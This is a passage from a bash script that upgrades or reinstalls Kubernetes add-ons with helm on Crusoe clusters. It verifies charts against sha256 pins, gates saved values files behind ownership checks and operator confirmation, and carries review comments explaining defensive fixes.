        result "$BAD" "$name" "the values file at $backup was not written by this script (it must be a regular non-symlink file owned by $(id -u), mode 0600, in a directory that is not group- or world-writable), nothing changed. Inspect it, and if it is yours move it to a private directory and re-run"
        failures=$((failures+1)); continue
      fi
      if [[ "$MODE" == list ]]; then
        # FAIL, not SKIP (found by review, 2026-11-24: the branch's own
        # comment says a lost watch agent must not read as clean — a
        # --list survey exited 0 with a lost add-on, and the harness's
        # rc-gated survey stage never saw it)
        result "$BAD" "$name" "an interrupted reinstall left its values in $backup and the cluster has no watch agent; re-run without --list to complete it (the chart is re-verified against its sha256 pin first)"
        failures=$((failures+1)); continue
      fi
      # SNAPSHOT the confirmed bytes (found by review, 2026-11-24: the
      # checks and the install below re-read the file BY PATH, and the
      # helm pull + sha256 between them takes seconds — an attacker who
      # owns the planted file can rewrite it after the operator's `y`
      # and the greps, and helm installs the swapped bytes. The guards
      # and the install run on the copy, which the attacker cannot
      # rename or rewrite.
      #
      # The snapshot is taken AFTER the operator confirms (found by
      # review, 2026-11-24: the first version copied BEFORE the prompt
      # and told the operator to `less` the live CWD path — so the
      # operator inspected one file and helm installed a snapshot of
      # what existed before they looked. The prompt now names the
      # snapshot; what is inspected is what is installed.)
      backup_snap="$tmp/$name-confirmed-values.yaml"
      # The backup is an UNTRUSTED CWD file (found by review, 2026-11-24:
      # the name is predictable — a cksum of the non-secret API URL — and
      # the branch accepted any file at it, for every cluster that never
      # had the watch agent, not just an interrupted reinstall. The
      # content guards below reject image/registry keys, but every other
      # chart value would still be attacker-controlled. Apply mode now
      # requires the operator to confirm the file is theirs; a
      # non-interactive run (CI, EMUDHRA_E2E) refuses instead.)
      if [[ "$MODE" == apply && -t 0 ]]; then
        cp "$backup" "$backup_snap" 2>/dev/null || {
          result "$BAD" "$name" "cannot read the values file at $backup, nothing changed. Inspect it, fix its permissions, and re-run"
          failures=$((failures+1)); continue
        }
        printf 'Found %s in the current directory.\nInspect it (it may contain credentials): less %s\nInstall crusoe-watch-agent with these values? [y/N] ' "$backup" "$backup_snap" >&2
        read -r answer || answer=""
        [[ "$answer" == y || "$answer" == Y ]] || {
          # FAIL, not SKIP (found by review, 2026-11-24: this branch
          # only runs when the cluster has NO watch agent — declining
          # leaves it missing, and a SKIP let the run exit 0 with a
          # clean summary while the add-on is gone, the exact case the
          # branch's own comment says must be reported as a failure)
          result "$BAD" "$name" "not reinstalled: the values file was not confirmed, so the cluster still has no watch agent. Its values are in $backup (it may contain credentials; delete it once the reinstall is done); re-run and confirm to complete the recovery"
          failures=$((failures+1)); continue
        }
      elif [[ "$MODE" == apply ]]; then
        result "$BAD" "$name" "not reinstalled: an unconfirmed values file exists at $backup and this run is non-interactive. Inspect it, then re-run from a terminal to confirm"
        failures=$((failures+1)); continue
      else
        # dry-run: snapshot for the guards, no install happens
        cp "$backup" "$backup_snap" 2>/dev/null || {
          result "$BAD" "$name" "cannot read the values file at $backup, nothing changed. Inspect it, fix its permissions, and re-run"
          failures=$((failures+1)); continue
        }
      fi
      why=""
      cmkv2_refusal "it is managed by the Crusoe control plane (CMKv2), which pins its chart version and could put the old version back after a helm change made here"
      # the guards run on the PARSED keys, not the raw text (found by
      # review, 2026-11-24: the greps only saw the literal text, so YAML
      # escapes — "reposit\\u006Fry" — anchors and aliases, or explicit
      # keys (? repository) decoded to a guarded key AFTER the grep and
      # sailed into the install. helm's own parser decides what the
      # keys ARE; the guard walks the parsed tree and refuses on any
      # guarded key with a non-empty value, wherever it lives.)
      if [[ -z "$why" ]]; then
        # the guard FAILS CLOSED (found by review, 2026-11-24: a
        # missing python3 or PyYAML, or any crash before the walk,
        # left guard_keys empty — no case arm matched, why stayed empty,
        # and the install ran with the file unchecked). Any non-zero
        # exit or empty output is a refusal.
        # Only SCALAR pins are refused (found by review, 2026-11-24:
        # the main path accepts an image: MAP — pullPolicy, pullSecrets
        # — and saves it as the backup; the recovery guard refused the
        # same map as a pin, so a cluster whose values carry one could
        # never finish the recovery. A dict or list value is not a
        # pin; a scalar is.)
        if ! guard_keys=$(python3 - "$backup_snap" <<'PYGUARD' 2>/dev/null
import sys, yaml
GUARDED_REG = {"imageregistry", "registry", "repository", "proxy"}
GUARDED_PIN = {"image", "tag", "digest"}
def walk(node, path):
    if isinstance(node, dict):
        for k, v in node.items():
            key = str(k).lower()
            # v is not None: yaml parses null and ~ to None, and
            # str(None) is "None" — non-empty, not "~" — so a null pin
            # the main-path grep explicitly allows (tag: null, ~)
            # read as a pin here and stuck the recovery (found by
            # review, 2026-11-25)
            if key in GUARDED_REG and v is not None and not isinstance(v, (dict, list)) and str(v).strip():
                print(f"registry {path}.{key}")
            elif key in GUARDED_PIN and v is not None and not isinstance(v, (dict, list)) and str(v).strip():
                print(f"pin {path}.{key}")
            walk(v, f"{path}.{key}")
    elif isinstance(node, list):
        for i, v in enumerate(node):
            walk(v, f"{path}[{i}]")
try:
    data = yaml.safe_load(open(sys.argv[1]).read()) or {}
except Exception as e:
    print(f"unparseable {e}")
    sys.exit(0)
walk(data, "")
print("clean")
PYGUARD
); then
          why="its saved values could not be checked (python3 with PyYAML is required); nothing was installed"
        fi
        case "$guard_keys" in
          *"unparseable"*)
            why="its saved values cannot be parsed as YAML, so they cannot be checked" ;;
          *"registry"*)
            why="its saved values point at a private registry or proxy" ;;
          *"pin"*)
            why="its saved values pin an image tag or digest" ;;
          *"clean"*) ;;  # the walker's success sentinel — nothing guarded found
          *)
            # empty or unexpected output on a zero exit: the guard ran but
            # did not confirm the file was walked (found by review,
            # 2026-11-25: *"" is the same pattern as *, so it matched ANY
            # output — including the empty output of a CLEAN file — and
            # refused every clean values file, so the recovery could never
            # finish. The walker now prints "clean" on success; only its
            # absence is a refusal.)
            [[ -z "$why" ]] && why="its saved values could not be checked; nothing was installed" ;;
        esac
      fi
      if [[ -n "$why" ]]; then
        if [[ $cmkv2 == yes ]]; then
          warn_result "$WARN" "$name" "not reinstalled: $why. Inspect the values file, remove the pin or registry override, and re-run"
          manual "$name: on a CMKv2 cluster the chart is pinned by the control plane — coordinate the reinstall with whoever manages the cluster"
        else
          result "$BAD" "$name" "not reinstalled: $why, so the saved values were not applied. Its values are in $backup (it may contain credentials; delete it once the reinstall is done). Inspect it, remove the pin or registry override, and re-run"
          failures=$((failures+1))
        fi
        continue
      fi
      chart_tgz="$tmp/$name-$fixed.tgz"
      if ! hm pull "$name" --repo "$repo" --version "$fixed" --destination "$tmp" >/dev/null 2>"$tmp/err"; then
        result "$BAD" "$name" "cannot fetch chart $fixed to complete the interrupted reinstall, nothing changed: $(tr -d '\n' < "$tmp/err"). Re-run this script; a persistent failure means the chart repo is unreachable from this network"
        failures=$((failures+1)); continue
      fi
      actual_sha=$(sha256sum "$chart_tgz" 2>/dev/null | awk '{print $1}')
      [[ -z "$actual_sha" ]] && actual_sha=$(shasum -a 256 "$chart_tgz" 2>/dev/null | awk '{print $1}')
      if [[ "$actual_sha" != "$chart_sha" ]]; then
        result "$BAD" "$name" "chart $fixed failed its integrity check (sha256 ${actual_sha:-none}, expected $chart_sha), nothing changed. Do not install it: re-run to retry the download, and treat a repeated mismatch as a compromised or changed upstream"
        failures=$((failures+1)); continue
      fi
      if [[ "$MODE" == dry-run ]]; then
        result "$OK" "$name" "would complete the interrupted reinstall: chart $fixed (verified sha256), values from $(backup_path "$name")"
        applied=$((applied+1)); continue
      fi
      if ! hm install "$release" "$chart_tgz" -n "$ns" -f "$backup_snap" --wait --timeout "$TIMEOUT" >/dev/null 2>"$tmp/err"; then
        # the retry must use the CONFIRMED SNAPSHOT, not the live CWD
        # file (found by review, 2026-11-24: the hint's -f pointed at
        # the untrusted path the defences exist for — an attacker can
        # rewrite it between the confirmation and the paste. The
        # snapshot is copied next to the chart survivor, outside $tmp,
        # so it survives the EXIT trap; the hint names THAT copy.)
        if survivor=$(save_verified_chart "$chart_tgz" "$name" "$fixed"); then
          # mktemp + umask 077 (found by review, 2026-11-24: a FIXED
          # name and plain cp let a co-tenant pre-create the file —
          # cp O_TRUNCs into their 0666 file, and the credentials the
          # message warns about land in it — or plant a symlink to
          # follow; and cp's default umask left the values 0644. The
          # random suffix cannot be pre-created; 0600 keeps the values
          # private; the hint names the printed path.)
          snap_survivor=""
          if keep=$(keep_dir); then
            snap_survivor="$keep/${name}-confirmed-values.yaml"
            if ! ( umask 077; cp "$backup_snap" "$snap_survivor" ) 2>/dev/null; then
              rm -f "$snap_survivor"; snap_survivor=""
            fi
          fi
          if [[ -n "$snap_survivor" ]]; then
            result "$BAD" "$name" "cannot complete the interrupted reinstall: $(tr -d '\n' < "$tmp/err"). The confirmed values are in $snap_survivor and the verified chart is in $survivor (both may contain credentials; delete them once the reinstall is done); retry with: $(helm_cmd) uninstall $release -n $ns ; $(helm_cmd) install $release $survivor -n $ns -f $snap_survivor — the uninstall first (a failed install --wait leaves a 'failed' release record holding the name); the tgz is the copy this run verified against its sha256 pin and the values are the bytes you confirmed"
          else
            result "$BAD" "$name" "cannot complete the interrupted reinstall: $(tr -d '\n' < "$tmp/err"). Its values are in $(backup_path "$name") (it may contain credentials; delete it once the reinstall is done); the confirmed copy could not be saved — re-run this script to re-verify, re-confirm and complete the reinstall"
          fi
        else
          result "$BAD" "$name" "cannot complete the interrupted reinstall: $(tr -d '\n' < "$tmp/err"). Its values are in $(backup_path "$name") (it may contain credentials; delete it once the reinstall is done); the verified chart could not be saved next to it — re-run this script to re-verify and complete the reinstall"
        fi
        failures=$((failures+1)); continue
      fi
      # KEEP the values backup (same rule as the main reinstall path:
      # the rollback of a reinstall needs it as the downgrade's input)
      # restore CMK's out-of-chart updateStrategy OnDelete patches
      # (found by review, 2026-12-01: the old note claimed the
      # pre-failure DaemonSet list "is gone" and printed a generic
      # <ds> placeholder — true BEFORE the install, but AFTER it the
      # DaemonSets exist again, so the script probes the recreated
      # set and restores by name, the same loop every other reinstall
      # path runs. The chart default (RollingUpdate) would restart the
      # log-collector pods under running workloads on the next chart
      # change — what CRUSOE-76856 exists to prevent. The probe cannot
      # know which DaemonSets CMK had patched before the failure, so
      # the manual note stays as the fallback naming the ones it
      # restored and the ones it could not.)
      DS_CACHE_KEY=""
      ds_probe "$ns" "$release" || true
      rec_od_names=$(ondelete_daemonsets "$ns" "$release" | tr '\n' ' '); rec_od_names="${rec_od_names% }"
      rec_od_restored=""
      if [[ -n "$DS_PROBE_FAILED" ]]; then
        manual "$name: the recovery reinstall could not check updateStrategy OnDelete ($DS_PROBE_FAILED); if CMK had patched OnDelete onto any of its DaemonSets, set it back: $(kubectl_cmd) -n $ns patch daemonset <ds> --type merge -p '{\"spec\":{\"updateStrategy\":{\"type\":\"OnDelete\",\"rollingUpdate\":null}}}'"
      else
        for ds in $rec_od_names; do
          if k "$ns" patch daemonset "$ds" --type merge -p '{"spec":{"updateStrategy":{"type":"OnDelete","rollingUpdate":null}}}' >/dev/null 2>"$tmp/err"; then
            note "kept updateStrategy OnDelete on DaemonSet $ds"
            rec_od_restored="$rec_od_restored $ds"
          else
            manual "$name: the recovery reinstall left DaemonSet $ns/$ds on the chart-default updateStrategy; set OnDelete back before any later chart change: $(kubectl_cmd) -n $ns patch daemonset $ds --type merge -p '{\"spec\":{\"updateStrategy\":{\"type\":\"OnDelete\",\"rollingUpdate\":null}}}'"
          fi
        done
        # the probe lists the DaemonSets the RECREATED release has; CMK's
        # pre-failure patches are unknowable, so the note still tells the
        # operator to check anything the list cannot have seen
        manual "$name: the recovery reinstall restored updateStrategy OnDelete on:$rec_od_restored — but the pre-failure DaemonSet list is gone; if CMK had patched OnDelete onto a DaemonSet this run could not see, set it back: $(kubectl_cmd) -n $ns patch daemonset <ds> --type merge -p '{\"spec\":{\"updateStrategy\":{\"type\":\"OnDelete\",\"rollingUpdate\":null}}}'"
      fi
      result "$OK" "$name" "completed the interrupted reinstall: chart $fixed (verified sha256), values restored; see the manual block about updateStrategy OnDelete"
      applied=$((applied+1)); continue
    fi
    skip_absent "$SKIP" "$name" "not installed (no helm release $ns/$release)"
    continue
  fi
  # A release that is not deployed is mid-operation or failed. Check this before
  # the version: a failed 'helm upgrade --wait' leaves the new revision at the
  # fixed chart with status 'failed' while the old one stays deployed, so the
  # version alone would report a rollout that never finished as already fixed.
  if [[ "$status" != deployed ]]; then
    # A FAILED release from an interrupted REINSTALL is recoverable
    # (found by review, 2026-11-24: without --atomic, a failed
    # `helm install --wait` still writes a 'failed' release record, so
    # the interrupted-reinstall branch — which needs an EMPTY chart —
    # never ran, and the printed retry would fail with "cannot re-use
    # a name that is still in use". Uninstall the dead record first,
    # then the next run takes the recovery branch.)
    if [[ $method == reinstall && "$status" == failed && "$MODE" == apply && -f "$(backup_path "$name")" ]]; then
      # the SAME untrusted-CWD gate as the interrupted-reinstall branch
      # (found by review, 2026-11-24: this path acted on the same
      # predictable backup file but uninstalled the release without any
      # confirmation — and a failed helm upgrade leaves the previous
      # revision's resources running, so a planted file could delete a
      # working watch agent)
      # the SAME ownership gate as the interrupted-reinstall branch
      # (found by review, 2026-11-25: this branch only checked -f and
      # asked y/N — a planted file at the predictable name could get
      # a working watch agent uninstalled with one y, and the next
      # run's ownership gate would then reject the file, leaving the
      # cluster with no watch agent and no automated way back)
      if ! trusted_backup "$(backup_path "$name")"; then
        result "$BAD" "$name" "the values file at $(backup_path "$name") was not written by this script (it must be a regular non-symlink file owned by $(id -u), mode 0600, in a directory that is not group- or world-writable), nothing changed. Inspect it, and if it is yours move it to a private directory and re-run"
        failures=$((failures+1)); continue
      fi
      confirmed=no
      if [[ -t 0 ]]; then
        printf 'Found %s in the current directory and a failed %s release.\nInspect the file (it may contain credentials): less %s\nRemove the failed release so the reinstall can be completed? [y/N] ' "$(backup_path "$name")" "$release" "$(backup_path "$name")" >&2
        read -r answer || answer=""
        [[ "$answer" == y || "$answer" == Y ]] && confirmed=yes
      fi
      if [[ $confirmed != yes ]]; then
        # FAIL, not SKIP (found by review, 2026-11-24: the add-on is in
        # a failed helm state — broken, not skipped — and the sibling
        # interrupted-reinstall branch already FAILs this same
        # non-interactive case; a SKIP let the run exit 0 with the
        # add-on broken)
        result "$BAD" "$name" "not reinstalled: the failed release was left in place and this run is non-interactive. Inspect the values file, then re-run from a terminal to confirm: $(backup_path "$name") (it may contain credentials; delete it once the reinstall is done)"
        failures=$((failures+1)); continue
      fi
      if hm uninstall "$release" -n "$ns" >/dev/null 2>"$tmp/err"; then
        note "$name: removed the failed release record from the interrupted reinstall; re-run to complete the recovery (the chart is re-verified against its sha256 pin first)"
        # FAIL, not SKIP (found by review, 2026-11-24: this run just
        # removed the release — the cluster has no watch agent until the
        # re-run completes the reinstall; a clean summary here would
        # hide a removed add-on)
        result "$BAD" "$name" "the failed release was removed; re-run this script to complete the reinstall from the saved values in $(backup_path "$name") (it may contain credentials; delete it once the reinstall is done)"
        failures=$((failures+1)); continue
      fi
    fi
    hint=""
    [[ $method == reinstall ]] && hint=" If a reinstall failed, its values are in $(backup_path "$name")."
    # the hand-run rollback/complete is a template change that reverts
    # the live OnDelete drift (found by review, 2026-12-01: the hint sent
    # the operator to helm history with no OnDelete warning)
    ds_probe "$ns" "$release" || true
    stuck_od_names=$(ondelete_daemonsets "$ns" "$release" | tr '\n' ' '); stuck_od_names="${stuck_od_names% }"
    if [[ -n "$stuck_od_names" ]]; then
      hint="$hint NB: a helm rollback reverts updateStrategy OnDelete on:$stuck_od_names; set it back afterwards (see the manual block)."
      manual "$name: after resolving the stuck release by hand, set updateStrategy OnDelete back on: $stuck_od_names — $(kubectl_cmd) -n $ns patch daemonset <ds> --type merge -p '{\"spec\":{\"updateStrategy\":{\"type\":\"OnDelete\",\"rollingUpdate\":null}}}'"
    fi
    result "$BAD" "$name" "not upgraded: its helm release is in state '$status', so an earlier helm operation did not finish. Check: $(helm_cmd) -n $ns history $release and either roll back or complete it yourself.$hint"
    failures=$((failures+1)); continue
  fi
  if ver_ge "$current" "$fixed"; then
    # the chart has the fix, but pods still on the old version are still
    # vulnerable, so a re-run must not turn the previous run's FAIL into OK.
    # The VALUES are checked too (found by review, 2026-11-24: a customer
    # who upgraded themselves with --reuse-values keeps a pinned
    # image.tag — the chart moves, the pods do not, and the DaemonSet
    # counts still read fully-rolled because the template DID roll, to
    # the pinned old image. The OK verdict is only valid when the
    # chart's own default image is in use.)
    if ! hm get values "$release" -n "$ns" -o yaml > "$tmp/$name-values.yaml" 2>"$tmp/err"; then
      result "$BAD" "$name" "cannot read its helm values, so the pinned-image check cannot run: $(tr -d '\n' < "$tmp/err"). Re-run this script; if it persists, check the error above and your cluster access"
      failures=$((failures+1)); continue
    fi
    grep -qx 'null' "$tmp/$name-values.yaml" && : > "$tmp/$name-values.yaml"
    if grep -qE '^[[:space:]]*(imageRegistry|registry|repository|proxy):' "$tmp/$name-values.yaml"; then
      result "$BAD" "$name" "not confirmed fixed: chart $current$(ver_label "$app") has the fix, but its values point at a private registry or proxy, so the image in use cannot be confirmed. Inspect the values, remove the registry override, and re-run"
      failures=$((failures+1)); continue
    fi
    if grep -E '^[[:space:]]*(image|tag|digest):[[:space:]]*[^[:space:]#]' "$tmp/$name-values.yaml" \
       | grep -qvE "^[[:space:]]*(image|tag|digest):[[:space:]]*(null|~|\"\"|'')([[:space:]]*)\$"; then
      result "$BAD" "$name" "not confirmed fixed: chart $current$(ver_label "$app") has the fix, but its values pin an image tag or digest, which keeps the pods on the old image. Inspect the values, remove the pin, and re-run"
      failures=$((failures+1)); continue
    fi
    ds_probe "$ns" "$release" || true
    od=$(behind_daemonsets "$ns" "$release" OnDelete); ru=$(behind_daemonsets "$ns" "$release" rolling)
    if [[ -n "$DS_PROBE_FAILED" ]]; then
      # a failed listing must not read as "nothing behind" (found by
      # review, 2026-11-24: the OK below then claimed the fix without
      # the OnDelete pods ever being checked)
      result "$BAD" "$name" "chart $current$(ver_label "$app") has the fix, but $DS_PROBE_FAILED, so the pods were not checked. Re-run this script; if it persists, check the error above and your cluster access"
      failures=$((failures+1)); continue
    fi
    if [[ -n "$od" ]]; then
      result "$BAD" "$name" "chart $current$(ver_label "$app") has the fix, but these DaemonSets use updateStrategy OnDelete and still run the old version on some pods:$od. Manual action needed: $(ondelete_step "$ns")"
      manual "$name: in namespace $ns, for$od: $(ondelete_step "$ns")"
      failures=$((failures+1)); continue
    elif [[ -n "$ru" ]]; then
      result "$BAD" "$name" "chart $current$(ver_label "$app") has the fix, but the rollout of these DaemonSets has not finished:$ru. Check why the pods are not updated: $(kubectl_cmd) -n $ns get pods -o wide"
      failures=$((failures+1)); continue
    fi
    # the release's DEPLOYMENTS too (found by review, 2026-11-25: the
    # OK above checked only DaemonSets — the CSI driver's controller
    # Deployments and the watch agent Deployment were never verified,
    # so an upgrade without --wait read as fixed while the old
    # ReplicaSet kept serving)
    if ! release_deployments "$ns" "$release" >/dev/null; then
      result "$BAD" "$name" "chart $current$(ver_label "$app") has the fix, but $RELDEP_PROBE_FAILED, so its Deployments were not checked. Re-run this script; if it persists, check the error above and your cluster access"
      failures=$((failures+1)); continue
    fi
    dep_behind=$(behind_deployments "$ns" "$release")
    if [[ -n "$dep_behind" ]]; then
      result "$BAD" "$name" "chart $current$(ver_label "$app") has the fix, but the rollout of its Deployments has not finished:$dep_behind. Check why the pods are not updated: $(kubectl_cmd) -n $ns get pods -o wide"
      failures=$((failures+1)); continue
    fi
    result "$OK" "$name" "already on chart $current$(ver_label "$app"), which has the fix"
    skipped=$((skipped+1)); continue
  fi
  # the user-supplied values: the private-registry check reads them, and the
  # reinstall carries them across. Fetched once and checked here so a failure
  # stops the run before anything is changed: reinstalling with an empty values
  # file would drop the cluster's configuration, and a reinstalled release has
  # no earlier revision to go back to.
  if ! hm get values "$release" -n "$ns" -o yaml > "$tmp/$name-values.yaml" 2>"$tmp/err"; then
    result "$BAD" "$name" "cannot read its helm values, nothing changed: $(tr -d '\n' < "$tmp/err"). Re-run this script; if it persists, check the error above and your cluster access"
    failures=$((failures+1)); continue
  fi
  grep -qx 'null' "$tmp/$name-values.yaml" && : > "$tmp/$name-values.yaml"
  why=""
  cmkv2_refusal "it is managed by the Crusoe control plane (CMKv2), which pins its chart version and could put the old version back after a helm change made here"
  if [[ -n "$why" ]]; then
    :
  elif [[ "$floor" != - ]] && ! ver_ge "${app:-0}" "$floor"; then
    if [[ -n "$app" ]]; then
      why="it runs ${app_name:+$app_name }$app, older than ${app_name:+$app_name }$floor, the oldest version that can be upgraded unattended"
    else
      why="its ${app_name:-app} version is unknown, so it cannot be checked against $floor, the oldest version that can be upgraded unattended"
    fi
  elif grep -qE '^[[:space:]]*(imageRegistry|registry|repository|proxy):' "$tmp/$name-values.yaml"; then
    # private clusters pull charts and images from their own registry, which
    # this script cannot see; the fixed chart's default image may not be reachable
    why="its values point at a private registry or proxy"
  elif grep -E '^[[:space:]]*(image|tag|digest):[[:space:]]*[^[:space:]#]' "$tmp/$name-values.yaml" \
       | grep -qvE "^[[:space:]]*(image|tag|digest):[[:space:]]*(null|~|\"\"|'')([[:space:]]*)\$"; then
    # PER-KEY evaluation (found by review, 2026-11-24: the previous
    # two-grep form applied the null exclusion FILE-WIDE, so one
    # `digest: null` anywhere disabled the guard for a real
    # `tag: v0.4.11` elsewhere in the values — the exact pin this
    # check exists to catch; and the quote-excluding class also
    # skipped quoted pins like tag: "v0.4.11"). The first grep keeps
    # every non-empty value (quoted or not); the second drops the
    # null/~/empty/quoted-empty scalars PER LINE; anything left is a
    # real pin.
    # a pinned image tag or digest in the values survives the upgrade (helm
    # reuses the values, and the reinstall passes them with -f), so the chart
    # would move but the pods would keep the old, vulnerable image
    why="its values pin an image tag or digest, which the upgrade would keep, so the add-on would still run the old image"
  elif [[ $name == crusoe-csi-driver ]] && { csi_topology_collision || [[ -n "$CSI_PROBE_FAILED" ]]; }; then
    # the probe runs INSIDE this condition (found by review, 2026-11-24:
    # checking CSI_PROBE_FAILED before the first probe run meant the
    # flag was always empty at the check — a failed get nodes then
    # returned false from the collision test, why stayed empty, and the
    # upgrade went ahead, the exact crashloop this guard prevents)
    if [[ -n "$CSI_PROBE_FAILED" ]]; then
      why="$CSI_PROBE_FAILED, so the upgrade is refused rather than risk crashlooping the node-driver-registrar"
    else
      why="some nodes carry the stale topology label fs.csi.crusoe.ai/supports-shared-disks=false from an older driver, which the upgrade would crashloop the node-driver-registrar on; fix the label first (see the manual action below)"
    fi
  fi
  if [[ -n "$why" ]]; then
    # CMKv2-managed is ADVICE (the control plane owns the fix): WARN, not
    # FAIL — a FAIL means the script's own remediation was blocked, and
    # here there is nothing the script could do. The other refusals
    # (version floor, private registry, stale release) stay FAIL: the
    # script's upgrade was blocked by something on the cluster.
    if [[ $cmkv2 == yes ]]; then
      warn_result "$WARN" "$name" "not upgraded ($(version_change flat)): $why. This add-on is managed by the Crusoe control plane — coordinate the upgrade with whoever manages it"
      manual "$name: on a CMKv2 cluster the chart is pinned by the control plane — coordinate the upgrade with whoever manages the cluster"
      continue
    fi
    # no "managed by the Crusoe control plane" here (found by review,
    # 2026-11-26: this branch only runs when $cmkv2 != yes, so the
    # refusal is the version floor, a private registry, an image pin
    # or the CSI topology label — all things the CUSTOMER can fix
    # themselves, and the copied CMKv2 sentence pointed them away from
    # that fix and at a support ticket instead)
    result "$BAD" "$name" "not upgraded ($(version_change flat)): $why"
    # the probe already ran in the elif above; only a REAL collision
    # (not a failed probe) gets the label-fix hint
    if [[ $name == crusoe-csi-driver && -n "$CSI_BAD_NODES" ]]; then
      manual "$name: fix the stale topology label on: $CSI_BAD_NODES (see https://docs.crusoe.ai/upgrade-csi-driver/#topology-label-collision-on-older-clusters): for each node, either recreate it, or: $(kubectl_cmd) label node <node> fs.csi.crusoe.ai/supports-shared-disks=true --overwrite ; then re-run this script"
    fi
    failures=$((failures+1)); continue
  fi

  # OnDelete DaemonSets keep their pods on the old version after an upgrade;
  # a reinstall recreates them, so only an in-place upgrade leaves a manual step
  ds_probe "$ns" "$release" || true
  od_names=$(ondelete_daemonsets "$ns" "$release" | tr '\n' ' '); od_names="${od_names% }"
  if [[ -n "$DS_PROBE_FAILED" ]]; then
    result "$BAD" "$name" "not upgraded: $DS_PROBE_FAILED, so the OnDelete manual step cannot be determined. Re-run this script; if it persists, check the error above and your cluster access"
    failures=$((failures+1)); continue
  fi
  od_note=""; od_failed=""
  if [[ -n "$od_names" && $method == upgrade ]]; then
    od_note="; manual action will be needed afterwards: the pods of $od_names (updateStrategy OnDelete) stay on the old version until deleted"
    # in apply mode the post-upgrade check records the step only if pods really are behind
    [[ "$MODE" != apply ]] && manual "$name: after the upgrade, for $od_names (updateStrategy OnDelete): $(ondelete_step "$ns")"
  fi

  # ----- list -----
  if [[ "$MODE" == list ]]; then
    result "$SKIP" "$name" "not fixed; will $method $(version_change paren)$od_note"
    skipped=$((skipped+1)); continue
  fi

  # ----- chart integrity -----
  # The chart is fetched and its sha256 verified BEFORE any install path
  # (found by review, 2026-11-24: --version resolves through whatever
  # index.yaml the repo serves at run time, and an HTTP repo can
  # republish the same version — the same supply-chain risk the image
  # digest pins exist for, with cluster-admin reach). helm pull writes
  # the tgz; a mismatch refuses the add-on without touching the cluster.
  chart_tgz="$tmp/$name-$fixed.tgz"
  if ! hm pull "$name" --repo "$repo" --version "$fixed" --destination "$tmp" >/dev/null 2>"$tmp/err"; then
    result "$BAD" "$name" "cannot fetch chart $fixed from the repo, nothing changed: $(tr -d '\n' < "$tmp/err"). Re-run this script; a persistent failure means the chart repo is unreachable from this network"
    failures=$((failures+1)); continue
  fi
  # portable: macOS ships shasum, Linux sha256sum
  actual_sha=$(sha256sum "$chart_tgz" 2>/dev/null | awk '{print $1}')
  [[ -z "$actual_sha" ]] && actual_sha=$(shasum -a 256 "$chart_tgz" 2>/dev/null | awk '{print $1}')
  if [[ "$actual_sha" != "$chart_sha" ]]; then
    result "$BAD" "$name" "chart $fixed failed its integrity check (sha256 ${actual_sha:-none}, expected $chart_sha), nothing changed. Do not install it: re-run to retry the download, and treat a repeated mismatch as a compromised or changed upstream"
    failures=$((failures+1)); continue
  fi

  # ----- dry-run -----
  # Both methods are validated as an upgrade: the reinstall renders the same
  # chart with the same values, and a server-side dry run of an install would
  # collide with the release that is still there.
  # The VERIFIED tgz is what gets installed (found by review, 2026-11-24:
  # --repo re-resolves the chart on every call, so the pull that was
  # hashed and the install that ran were two different downloads — a
  # republished tgz passed the check and got installed. Every path below
  # passes the local file; nothing resolves from the repo again.)
  if [[ "$MODE" == dry-run ]]; then
    if hm upgrade "$release" "$chart_tgz" -n "$ns" --reset-then-reuse-values --dry-run=server >/dev/null 2>"$tmp/err"; then
      result "$OK" "$name" "chart $fixed accepted by the API server (dry run); would $method $(version_change paren)$od_note"
      applied=$((applied+1))
    else
      result "$BAD" "$name" "chart $fixed rejected: $(tr -d '\n' < "$tmp/err")"; failures=$((failures+1))
    fi
    continue
  fi

  # ----- apply -----
  verb=upgrading; [[ $method == reinstall ]] && verb=reinstalling
  log_debug "$name: $verb $(version_change paren)"
  if [[ $method == upgrade ]]; then
    if ! hm upgrade "$release" "$chart_tgz" -n "$ns" --reset-then-reuse-values --wait --timeout "$TIMEOUT" >/dev/null 2>"$tmp/err"; then
      # a failed --wait has usually already applied the manifests, so
      # the OnDelete restore must run HERE too (found by review,
      # 2026-11-25: the restore only ran after a successful upgrade,
      # so a timeout left the reverted RollingUpdate in place and the
      # suggested helm rollback — another template change — rolled
      # every node-plugin pod under running workloads)
      if [[ -n "$od_names" ]]; then
        for ds in $od_names; do
          if ! k "$ns" patch daemonset "$ds" --type merge -p '{"spec":{"updateStrategy":{"type":"OnDelete","rollingUpdate":null}}}' >/dev/null 2>"$tmp/err"; then
            manual "$name: the failed upgrade may have dropped updateStrategy OnDelete from DaemonSet $ns/$ds; set it back before any rollback or later chart change: $(kubectl_cmd) -n $ns patch daemonset $ds --type merge -p '{\"spec\":{\"updateStrategy\":{\"type\":\"OnDelete\",\"rollingUpdate\":null}}}'"
          else
            note "$name: restored updateStrategy OnDelete on DaemonSet $ds after the failed upgrade"
          fi
        done
        # the restore ran, but the suggested helm rollback REVERTS it
        # (found by review, 2026-12-01: the hint said "see the manual
        # block", but the block only carried the restore command when a
        # restore FAILED — on the success side the operator's rollback
        # silently left the DaemonSets on RollingUpdate)
        manual "$name: if you run the suggested helm rollback, set updateStrategy OnDelete back afterwards on: $od_names — $(kubectl_cmd) -n $ns patch daemonset <ds> --type merge -p '{\"spec\":{\"updateStrategy\":{\"type\":\"OnDelete\",\"rollingUpdate\":null}}}'"
      fi
      result "$BAD" "$name" "helm upgrade failed: $(tr -d '\n' < "$tmp/err"). Check: $(helm_cmd) -n $ns history $release ; roll back with: $(helm_cmd) -n $ns rollback $release (the OnDelete restore above already ran; the rollback itself is another template change that reverts it — see the manual block)"
      failures=$((failures+1)); continue
    fi
    # the DaemonSet listing changed: invalidate the cache (found by
    # review, 2026-11-24: the post-upgrade verify re-read the
    # PRE-upgrade listing — fully-rolled before the upgrade reads as
    # fully-rolled after it, so OnDelete pods still on the old image
    # were reported as "all pods ready")
    DS_CACHE_KEY=""
    # restore OnDelete AFTER the upgrade (found by review, 2026-11-24:
    # the pre-upgrade patch was a no-op — od_names are, by construction,
    # DaemonSets that ALREADY have OnDelete, so patching them beforehand
    # changed nothing the merge would respect; if the chart templates
    # updateStrategy, the three-way merge reverts the live drift and
    # the controller rolls the node-plugin pods under running workloads.
    # The restore cannot undo that first rollout, but it stops every
    # LATER one, and the verify reports the pods still behind.)
    if [[ -n "$od_names" ]]; then
      for ds in $od_names; do
        if ! k "$ns" patch daemonset "$ds" --type merge -p '{"spec":{"updateStrategy":{"type":"OnDelete","rollingUpdate":null}}}' >/dev/null 2>"$tmp/err"; then
